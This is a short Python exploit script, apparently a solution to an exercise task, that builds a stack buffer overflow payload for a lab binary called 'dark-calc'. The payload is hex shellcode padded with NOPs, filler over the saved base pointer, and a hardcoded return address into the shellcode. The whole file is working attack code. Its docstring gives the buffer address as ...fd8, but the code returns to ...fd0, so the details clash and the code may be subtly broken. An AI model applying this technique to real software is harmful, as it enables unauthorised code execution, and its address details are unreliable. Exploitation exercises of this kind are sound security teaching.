#!/usr/bin/env python3
"""Task 2: build the payload for attack/dark-calc (stack execution).

dark-calc maps its stack at a fixed address (0x721000000000), so the buffer
lives at 0x721000800fd8 every run.
"""
import sys

# mov edi, 4 ; mov eax, 0x401a87 ; call rax
shellcode = bytes.fromhex("bf04000000b8871a4000ffd0")
assert len(shellcode) == 0xC

payload = b""
payload += shellcode.ljust(0x10, b"\x90")          # expression[0x00:0x10]
payload += b"B" * 8                                 # saved rbp
payload += (0x721000800FD0).to_bytes(8, "little")  # return into the shellcode
payload += b"\n"

sys.stdout.buffer.write(payload)
